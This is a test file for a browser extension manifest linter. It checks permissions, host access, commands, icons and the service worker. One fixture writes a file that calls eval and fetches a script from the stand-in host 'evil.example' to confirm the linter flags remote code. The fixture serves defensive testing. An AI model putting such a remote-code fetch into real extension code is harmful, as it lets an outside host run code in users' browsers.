// @dr DR-02
import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { lintExtension } from "../../scripts/manifest-lint.ts";

const SRC = join(import.meta.dir, "..", "..", "extension");
let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "lw-ext-"));
  cpSync(SRC, dir, { recursive: true });
});
afterEach(() => rmSync(dir, { recursive: true, force: true }));

const edit = (fn: (m: Record<string, any>) => void) => {
  const m = JSON.parse(readFileSync(join(dir, "manifest.json"), "utf8"));
  fn(m);
  writeFileSync(join(dir, "manifest.json"), JSON.stringify(m));
};

describe("extension manifest contract", () => {
  test("the shipped extension passes with the four permissions, no host access and one command", () => {
    const r = lintExtension(SRC);
    expect(r.errors).toEqual([]);
    expect(r.permissions).toEqual(["activeTab", "contextMenus", "nativeMessaging", "scripting"]);
    expect(r.hostPermissions).toBe(0);
    expect(r.suggestedKeys).toBe(1);
    expect(r.extensionId).toMatch(/^[a-p]{32}$/);
  });

  test("an extra permission, a host permission, a content script or a missing key is an error", () => {
    edit((m) => m.permissions.push("storage"));
    expect(lintExtension(dir).errors.join("\n")).toContain("permissions must be exactly");
    edit((m) => (m.permissions = ["activeTab", "contextMenus", "nativeMessaging", "scripting"], m.host_permissions = ["https://*/*"]));
    expect(lintExtension(dir).errors.join("\n")).toContain("host_permissions");
    edit((m) => (m.host_permissions = [], m.content_scripts = [{ matches: ["https://*/*"], js: ["background.js"] }]));
    expect(lintExtension(dir).errors.join("\n")).toContain("content_scripts");
    edit((m) => (delete m.content_scripts, delete m.key));
    expect(lintExtension(dir).errors.join("\n")).toContain("key:");
  });

  test("a second command, a missing service worker or a missing state icon is an error", () => {
    edit((m) => (m.commands["second"] = { description: "x" }));
    expect(lintExtension(dir).errors.join("\n")).toContain("exactly one command");
    rmSync(join(dir, "icons", "failed-48.png"));
    expect(lintExtension(dir).errors.join("\n")).toContain("icons/failed-48.png");
    rmSync(join(dir, "background.js"));
    expect(lintExtension(dir).errors.join("\n")).toContain("service_worker");
  });

  test("remote code and APIs without a permission are errors", () => {
    writeFileSync(join(dir, "lib", "bad.js"), 'export const x = eval("1");\nfetch("https://evil.example/a.js");\nchrome.storage.local.get("a");\n');
    const errors = lintExtension(dir).errors.join("\n");
    expect(errors).toContain("lib/bad.js: eval");
    expect(errors).toContain("a hard-coded web address");
    expect(errors).toContain("permission the extension does not request");
  });
});
